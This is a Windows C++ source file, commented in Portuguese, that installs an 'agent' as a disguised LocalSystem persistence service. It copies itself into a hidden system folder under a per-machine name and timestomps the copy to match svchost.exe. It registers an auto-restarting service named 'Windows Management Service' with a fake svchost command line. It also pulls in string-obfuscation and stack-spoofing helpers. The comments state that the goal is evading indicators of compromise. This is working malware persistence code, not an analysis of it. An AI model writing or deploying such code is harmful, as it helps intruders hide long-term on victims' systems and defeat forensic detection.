// language: C++, file: service_install.cpp, target: Windows 10/11, MinGW g++ -std=c++20
//
// Registra o agente como servico LocalSystem com nome e linha de comando de
// svchost. Sem ServiceDll, sem tocar no grupo netsvcs: se o payload falhar, o
// servico reinicia e o sistema nao sente nada.
//
// Nome do servico e caminho sao fixos para o auto-reparo saber o que conferir.

#include "service_install.h"

#include "agent_naming.h"
#include "file_utils.h"
#include "obfuscate.h"

#include <windows.h>

#include <string>
#include <vector>

#include "stack_spoof_api.h"

namespace {

std::wstring module_path() {
    std::vector<wchar_t> buffer(MAX_PATH);
    for (;;) {
        const DWORD copied = GetModuleFileNameW(
            nullptr, buffer.data(), static_cast<DWORD>(buffer.size()));
        if (copied == 0) return {};
        if (copied < buffer.size()) return std::wstring(buffer.data(), copied);
        buffer.resize(buffer.size() * 2);
    }
}

bool elevated() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) return false;
    TOKEN_ELEVATION info = {};
    DWORD size = sizeof(info);
    const bool result =
        GetTokenInformation(token, TokenElevation, &info, size, &size) != FALSE &&
        info.TokenIsElevated != 0;
    CloseHandle(token);
    return result;
}

// Carimba no arquivo copiado a mesma data do svchost do sistema: a data de
// instalacao deixa de ser um indicador no disco.
void timestomp(const std::wstring& path) {
    wchar_t system_directory[MAX_PATH] = {};
    if (!GetSystemDirectoryW(system_directory, MAX_PATH)) return;
    const std::wstring reference =
        std::wstring(system_directory) + OBW(L"\\svchost.exe");

    WIN32_FILE_ATTRIBUTE_DATA data = {};
    if (!GetFileAttributesExW(reference.c_str(), GetFileExInfoStandard, &data)) {
        return;
    }
    HANDLE file = CreateFileW(path.c_str(), FILE_WRITE_ATTRIBUTES,
                              FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                              OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, nullptr);
    if (file == INVALID_HANDLE_VALUE) return;
    SetFileTime(file, &data.ftCreationTime, &data.ftLastAccessTime,
                &data.ftLastWriteTime);
    CloseHandle(file);
}

std::wstring service_name() {
    // Derivado por maquina. O bootstrap usa o mesmo valor no dispatcher.
    return naming::service_name();
}

std::wstring host_path() {
    wchar_t program_data[MAX_PATH] = {};
    if (!GetEnvironmentVariableW(OBW(L"PROGRAMDATA").c_str(), program_data,
                                 MAX_PATH)) {
        return {};
    }
    const std::wstring directory =
        std::wstring(program_data) + OBW(L"\\Microsoft\\Windows\\Caches");
    ensure_directory(directory);
    // Nome derivado: "svchost.exe" em ProgramData era IOC de frota inteira.
    return join_path(directory, naming::process_file_name());
}

}  // namespace

namespace service_host {

bool install() {
    if (!elevated()) return false;

    const std::wstring current = module_path();
    const std::wstring host = host_path();
    if (current.empty() || host.empty()) return false;

    if (_wcsicmp(current.c_str(), host.c_str()) != 0) {
        const std::wstring temporary = host + L".new";
        DeleteFileW(temporary.c_str());
        if (!CopyFileW(current.c_str(), temporary.c_str(), FALSE)) {
            if (!file_exists(host)) return false;
        } else if (!MoveFileExW(temporary.c_str(), host.c_str(),
                                MOVEFILE_REPLACE_EXISTING)) {
            DeleteFileW(temporary.c_str());
            if (!file_exists(host)) return false;
        }
    }
    SetFileAttributesW(host.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    timestomp(host);

    const std::wstring command = L"\"" + host + L"\" -k netsvcs";
    const std::wstring label = service_name();

    SC_HANDLE manager = OpenSCManagerW(nullptr, nullptr,
                                       SC_MANAGER_CREATE_SERVICE | SC_MANAGER_CONNECT);
    if (!manager) return false;

    SC_HANDLE service = CreateServiceW(
        manager, label.c_str(), OBW(L"Windows Management Service").c_str(),
        SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS, SERVICE_AUTO_START,
        SERVICE_ERROR_IGNORE, command.c_str(), nullptr, nullptr, nullptr,
        OBW(L"LocalSystem").c_str(), nullptr);

    if (!service) {
        const DWORD error = GetLastError();
        if (error == ERROR_SERVICE_EXISTS) {
            service = OpenServiceW(manager, label.c_str(), SERVICE_ALL_ACCESS);
            if (service) {
                ChangeServiceConfigW(service, SERVICE_NO_CHANGE, SERVICE_AUTO_START,
                                     SERVICE_NO_CHANGE, command.c_str(), nullptr,
                                     nullptr, nullptr, nullptr, nullptr, nullptr);
            }
        }
    }

    bool ok = false;
    if (service) {
        std::wstring description_text =
            OBW(L"Gerencia a configuracao de componentes do sistema.");
        SERVICE_DESCRIPTIONW description = {};
        description.lpDescription = description_text.data();
        ChangeServiceConfig2W(service, SERVICE_CONFIG_DESCRIPTION, &description);

        // recuperacao: se cair, o SCM sobe de novo - o servico nao fica morto
        SC_ACTION actions[2] = {};
        actions[0].Type = SC_ACTION_RESTART;
        actions[0].Delay = 5000;
        actions[1].Type = SC_ACTION_RESTART;
        actions[1].Delay = 15000;
        SERVICE_FAILURE_ACTIONSW failure = {};
        failure.dwResetPeriod = 86400;
        failure.cActions = 2;
        failure.lpsaActions = actions;
        ChangeServiceConfig2W(service, SERVICE_CONFIG_FAILURE_ACTIONS, &failure);

        if (!StartServiceW(service, 0, nullptr)) {
            const DWORD error = GetLastError();
            ok = error == ERROR_SERVICE_ALREADY_RUNNING;
        } else {
            ok = true;
        }
        CloseServiceHandle(service);
    }

    CloseServiceHandle(manager);
    return ok;
}

bool is_installed() {
    SC_HANDLE manager = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!manager) return false;
    SC_HANDLE service = OpenServiceW(manager, service_name().c_str(),
                                     SERVICE_QUERY_STATUS);
    const bool exists = service != nullptr;
    if (service) CloseServiceHandle(service);
    CloseServiceHandle(manager);
    return exists;
}

}  // namespace service_host
